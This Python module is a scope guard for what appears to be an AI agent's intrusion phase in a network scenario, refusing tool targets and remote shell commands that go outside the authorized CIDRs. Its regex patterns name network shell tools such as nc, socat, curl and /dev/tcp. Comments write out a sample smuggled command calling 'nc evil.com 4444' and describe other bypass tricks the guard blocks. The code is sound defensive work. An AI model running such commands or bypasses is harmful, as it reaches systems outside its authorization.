"""Application-level destination checks shared by every execution profile."""
from __future__ import annotations
import ipaddress
import re
import shlex
from urllib.parse import urlsplit


# Prevent compromised scenario hosts from bridging into management networks.
_INTRUSION_DIRECT_TARGET_FIELDS = frozenset({"ip", "host", "broker", "target", "url"})


# A slash after a command name identifies a directory component (e.g.
# .ssh/authorized_keys), not that executable. Absolute executable paths such
# as /usr/bin/ssh still match; later network commands remain checked.
_INTRUSION_NETWORK_COMMAND_RE = re.compile(
    r"\b(?:ping6?|nmap|nc|ncat|netcat|ssh|scp|sftp|curl|wget|telnet|ftp|"
    r"mosquitto_(?:sub|pub)|mysql|redis-cli|snmp(?:get|walk)?|smbclient|"
    r"rpcclient|traceroute|tracepath|dig|host|python(?:3)?|perl|ruby|node)\b(?!/)",
    re.IGNORECASE,
)


_INTRUSION_IPV4_RE = re.compile(
    r"(?<![\d.])(?:\d{1,3}\.){3}\d{1,3}(?:/\d{1,2})?(?![\d.])"
)


_INTRUSION_IPV4_PREFIX_RE = re.compile(
    r"(?<![\d.])(?:\d{1,3}\.){3}(?!\d)"
)


def _intrusion_scope_networks(raw_subnets: object) -> list[ipaddress._BaseNetwork]:
    """Parse the scenario CIDRs used as the Phase 5 authorization boundary."""
    networks: list[ipaddress._BaseNetwork] = []
    for raw in re.split(r"[\s,]+", str(raw_subnets or "").strip()):
        if not raw:
            continue
        try:
            network = ipaddress.ip_network(raw, strict=False)
        except ValueError:
            continue
        if network not in networks:
            networks.append(network)
    return networks


def _intrusion_scope_candidates(value: object) -> list[tuple[str, ipaddress._BaseNetwork]]:
    """Extract IPv4 literals and shell prefixes from a tool argument."""
    text = str(value or "")
    candidates: list[tuple[str, ipaddress._BaseNetwork]] = []
    occupied: list[tuple[int, int]] = []
    for match in _INTRUSION_IPV4_RE.finditer(text):
        token = match.group(0)
        try:
            network = ipaddress.ip_network(token, strict=False)
        except ValueError:
            continue
        candidates.append((token, network))
        occupied.append(match.span())
    for match in _INTRUSION_IPV4_PREFIX_RE.finditer(text):
        if any(start < match.end() and match.start() < end for start, end in occupied):
            continue
        token = match.group(0)
        try:
            network = ipaddress.ip_network(f"{token}0/24", strict=False)
        except ValueError:
            continue
        candidates.append((token, network))
    return candidates



def _static_find_inspection(tokens: list[str]) -> bool:
    """Accept literal local paths and read-only find predicates only.

    Unknown predicates, file-writing actions, command execution and glob
    expansion never qualify for the local-inspection exception.
    """
    args = tokens[1:]
    if not args or any(re.search(r"[*?\[\]{}]", arg) for arg in args):
        return False
    index = 0
    while index < len(args) and (args[index].startswith("/") or args[index] == "."):
        index += 1
    if index == 0:
        return False
    while index < len(args):
        predicate = args[index]
        index += 1
        if predicate in {"-print", "-readable", "-writable", "-o", "-a", "-not"}:
            continue
        if index == len(args):
            return False
        value = args[index]
        index += 1
        if predicate in {"-name", "-iname"}:
            if not value or value.startswith("-"):
                return False
        elif predicate == "-type":
            if value not in {"b", "c", "d", "p", "f", "l", "s"}:
                return False
        elif predicate in {"-maxdepth", "-mindepth"}:
            if not re.fullmatch(r"[0-9]+", value):
                return False
        elif predicate == "-perm":
            if not re.fullmatch(r"[-/]?[0-7]{3,4}", value):
                return False
        else:
            return False
    return True


def _static_local_inspection(command: str) -> bool:
    """Recognize a small static read-only pipeline, never a shell program.

    Tool names used as patterns or which arguments are data. Find needs a
    positive predicate grammar: its execution and output actions are excluded.
    Keep the conservative check for substitutions, interpreters, control flow,
    arbitrary redirects, malformed quoting, or any other command.
    """
    if re.search(r"[`\n\r]|\$(?:[({]|[A-Za-z0-9_@*?!#-])", command):
        return False
    command = command.replace("2>/dev/null", " ")
    try:
        lexer = shlex.shlex(command, posix=True, punctuation_chars="|&;()<>")
        lexer.whitespace_split = True
        lexer.commenters = ""
        tokens = list(lexer)
    except ValueError:
        return False
    segments: list[list[str]] = [[]]
    for token in tokens:
        if token == "|" and segments[-1]:
            segments.append([])
        elif token and set(token) <= set("|&;()<>"):
            return False
        else:
            segments[-1].append(token)
    for segment in segments:
        if not segment:
            return False
        if segment[0] == "find":
            if not _static_find_inspection(segment):
                return False
        elif segment[0] not in {"ls", "grep", "head", "tail", "which"}:
            return False
    return True


_NMAP_EXCLUDE_CAPABLE_TOOLS = frozenset({"nmap_discovery", "nmap_scan", "modbus_scan"})


def _intrusion_scope_violation(
    tool_name: str,
    kwargs: dict,
    raw_subnets: object,
    excluded_subnets: object = None,
) -> dict | None:
    """Return a structured refusal for an unverifiable Phase 5 destination.

    This is a capability boundary, not a model/profile limit: every model can
    still choose any tool, target, order, and command within the scenario
    networks. When ``excluded_subnets`` (or active context exclusions) are
    present, exact hits are always refused, and overlapping CIDRs are only
    permitted for nmap tools where the harness injects ``--exclude``.
    """
    from src.agent.network_scope import current_excluded_networks, to_excluded_networks

    allowed = _intrusion_scope_networks(raw_subnets)
    if not allowed:
        return {
            "ok": False,
            "error_kind": "intrusion_scope_unavailable",
            "error": "Phase 5 has no declared scenario CIDR; network action refused.",
        }
    excluded = (
        to_excluded_networks(excluded_subnets)
        if excluded_subnets not in (None, "", [])
        else current_excluded_networks()
    )

    def in_scope(candidate: ipaddress._BaseNetwork) -> bool:
        return any(candidate.version == network.version and candidate.subnet_of(network)
                   for network in allowed)

    def excluded_hit(candidate: ipaddress._BaseNetwork, *, allow_nmap_cidr: bool = False) -> str | None:
        for excl in excluded:
            if candidate.version != excl.version or not candidate.overlaps(excl):
                continue
            if candidate.subnet_of(excl):
                return str(excl.network_address) if excl.prefixlen == 32 else str(excl)
            if not (allow_nmap_cidr and tool_name in _NMAP_EXCLUDE_CAPABLE_TOOLS):
                return str(excl.network_address) if excl.prefixlen == 32 else str(excl)
        return None

    def refusal(kind: str, target: str, message: str) -> dict:
        return {
            "ok": False,
            "error_kind": kind,
            "error": message,
            "target": target,
            "allowed_subnets": [str(network) for network in allowed],
        }

    def _extract_url_ip(raw_url: str) -> str:
        # Only the URL authority is a destination. IPs in userinfo,
        # paths, queries and fragments are never authorization facts.
        if any(char.isspace() or ord(char) < 32 for char in raw_url):
            raise ValueError("invalid URL whitespace")
        parsed = urlsplit(raw_url)
        if parsed.scheme.casefold() not in {"http", "https", "ftp", "mqtt", "mqtts", "ws", "wss"}:
            raise ValueError("unsupported URL scheme")
        if not parsed.hostname:
            raise ValueError("missing URL host")
        _ = parsed.port  # Reject malformed authorities, too.
        return str(ipaddress.ip_address(parsed.hostname))

    # Direct tool destinations (including URL hosts) must be explicit IPv4
    # literals. Scenario targets are IP-addressed; an unresolvable hostname
    # cannot be proven to belong to the scenario and is therefore refused.
    direct_values = [
        (field, kwargs.get(field))
        for field in _INTRUSION_DIRECT_TARGET_FIELDS
        if kwargs.get(field) not in (None, "")
    ]
    for field, value in direct_values:
        raw_value = str(value).strip()
        try:
            if field == "url":
                tokens = [_extract_url_ip(raw_value)]
            elif field == "target":
                # Structured scanners (e.g. nmap_scan, nuclei_scan) accept
                # explicit IP/CIDR target lists or explicit IP-literal URLs.
                raw_tokens = [tok for tok in re.split(r"[\s,]+", raw_value) if tok]
                if not raw_tokens:
                    raise ValueError("empty target")
                tokens = [
                    _extract_url_ip(tok) if "://" in tok else tok
                    for tok in raw_tokens
                ]
            else:
                tokens = [str(ipaddress.ip_address(raw_value))]
            candidates = [(token, ipaddress.ip_network(token, strict=False))
                          for token in tokens]
        except ValueError:
            return refusal(
                "intrusion_target_unverifiable",
                field,
                f"Phase 5 {field} must resolve to an explicit IP inside the scenario CIDRs.",
            )
        for token, candidate in candidates:
            if not in_scope(candidate):
                return refusal(
                    "intrusion_target_out_of_scope",
                    token,
                    f"Phase 5 target {token} is outside the scenario authorization boundary.",
                )
            hit = excluded_hit(candidate, allow_nmap_cidr=(field == "target"))
            if hit is not None:
                return refusal(
                    "intrusion_target_excluded",
                    token,
                    f"Target {token} overlaps excluded host/subnet {hit}.",
                )

    # Commands passed to a compromised host are checked as well. Checking
    # only the SSH endpoint would still permit a router shell to scan its WAN
    # interface, which is exactly the failure mode this guard closes.
    command_fields: list[tuple[str, str]] = []
    if tool_name in {"ssh_exec", "ssh_login"} and kwargs.get("command") not in (None, ""):
        command_fields.append(("command", str(kwargs.get("command"))))
    if tool_name in {"ssh_login", "telnet_connect"} and kwargs.get("command_string") not in (None, ""):
        command_fields.append(("command_string", str(kwargs.get("command_string"))))

    for field, command in command_fields:
        # Strip unquoted shell comments (# ...) so an attacker cannot smuggle a
        # benign in-scope IP inside a comment to satisfy the destination check.
        uncommented = re.sub(r"(?:^|(?<=\s))#[^\n]*", "", command)
        candidates = _intrusion_scope_candidates(uncommented)
        for token, candidate in candidates:
            if not in_scope(candidate):
                return refusal(
                    "intrusion_command_out_of_scope",
                    token,
                    f"Phase 5 command {field} contains a destination outside the scenario CIDRs.",
                )
            hit = excluded_hit(candidate, allow_nmap_cidr=False)
            if hit is not None:
                return refusal(
                    "intrusion_command_excluded",
                    token,
                    f"Command {field} references excluded host/subnet {hit}.",
                )

        # Reject IPv6 literal destinations in network commands when no IPv6 CIDR is authorized.
        if _INTRUSION_NETWORK_COMMAND_RE.search(uncommented) and re.search(
            r"(?:\[[0-9a-fA-F:]{2,}\]|(?<![A-Za-z0-9_])(?:[0-9a-fA-F]{1,4}:){2,7}[0-9a-fA-F]{0,4}|::(?:1|ffff:[0-9a-fA-F:.]+))",
            uncommented,
        ):
            if not any(net.version == 6 for net in allowed):
                return refusal(
                    "intrusion_command_ipv6_unverifiable",
                    field,
                    f"Phase 5 command {field} contains an IPv6 destination outside the authorized IPv4 CIDRs.",
                )

        # Split shell commands on unquoted control operators (; && || | \n) so
        # one in-scope IP in an earlier segment (e.g. `echo 192.168.100.1; nc evil.com 4444`)
        # cannot authorize a separate network command, while keeping quoted regexes like
        # `grep -iE '^mysql|curl'` intact as data.
        def _split_unquoted_segments(cmd_text: str) -> list[str]:
            parts: list[str] = []
            buf: list[str] = []
            quote: str | None = None
            i = 0
            n = len(cmd_text)
            while i < n:
                ch = cmd_text[i]
                if quote is not None:
                    buf.append(ch)
                    if ch == "\\" and quote == '"' and i + 1 < n:
                        i += 1
                        buf.append(cmd_text[i])
                    elif ch == quote:
                        quote = None
                    i += 1
                    continue
                if ch in ("'", '"'):
                    quote = ch
                    buf.append(ch)
                    i += 1
                    continue
                if ch == "\\" and i + 1 < n:
                    buf.append(ch)
                    buf.append(cmd_text[i + 1])
                    i += 2
                    continue
                if cmd_text[i:i + 2] in ("&&", "||"):
                    seg = "".join(buf).strip()
                    if seg:
                        parts.append(seg)
                    buf = []
                    i += 2
                    continue
                if ch in (";", "|", "\n"):
                    seg = "".join(buf).strip()
                    if seg:
                        parts.append(seg)
                    buf = []
                    i += 1
                    continue
                buf.append(ch)
                i += 1
            tail = "".join(buf).strip()
            if tail:
                parts.append(tail)
            return parts

        if not _static_local_inspection(uncommented):
            segments = _split_unquoted_segments(uncommented)
            for seg in segments:
                if not _INTRUSION_NETWORK_COMMAND_RE.search(seg) and not re.search(
                    r"(?:/dev/(?:tcp|udp)/|\bsocat\b)", seg, re.IGNORECASE
                ):
                    continue
                if _static_local_inspection(seg):
                    continue
                seg_candidates = _intrusion_scope_candidates(seg)
                if not seg_candidates:
                    return refusal(
                        "intrusion_command_destination_unverifiable",
                        field,
                        f"Phase 5 command {field} has a network action without an explicit in-scope destination.",
                    )
                if re.search(r"[$`]", seg):
                    return refusal(
                        "intrusion_command_destination_unverifiable",
                        field,
                        f"Phase 5 command {field} uses variable/command expansion inside a network command.",
                    )
                if re.search(r"\b0x[0-9a-fA-F]{6,8}\b|(?<!\.)\b\d{8,10}\b(?!\.)", seg):
                    return refusal(
                        "intrusion_command_destination_unverifiable",
                        field,
                        f"Phase 5 command {field} contains a non-canonical numeric IP literal.",
                    )
                # Bare non-IPv4 hostname after network client invocation (e.g. `nc evil.com 4444`)
                if re.search(
                    r"\b(?:nc|ncat|netcat|ping|curl|wget|ssh|scp|ftp|telnet|dig|nslookup|socat|nmap)\b"
                    r"(?:\s+-[A-Za-z0-9=._/-]+)*\s+(?:[A-Za-z][A-Za-z0-9-]*\.[A-Za-z]{2,})\b",
                    seg,
                    re.IGNORECASE,
                ):
                    return refusal(
                        "intrusion_command_hostname_unverifiable",
                        field,
                        f"Phase 5 command {field} contains a hostname destination that is not scenario-authorized.",
                    )

        # Explicit hostnames in URI/user@host syntax bypass an IPv4-only
        # literal check; reject them even if another allowed IP appears in the
        # same command.
        if re.search(r"(?:https?|ftp|mqtt)://\s*[A-Za-z]", command, re.IGNORECASE):
            return refusal(
                "intrusion_command_hostname_unverifiable",
                field,
                f"Phase 5 command {field} contains a hostname destination that is not scenario-authorized.",
            )
        if re.search(r"@[A-Za-z][A-Za-z0-9_.-]*\b", command):
            return refusal(
                "intrusion_command_hostname_unverifiable",
                field,
                f"Phase 5 command {field} contains a hostname destination that is not scenario-authorized.",
            )

    return None
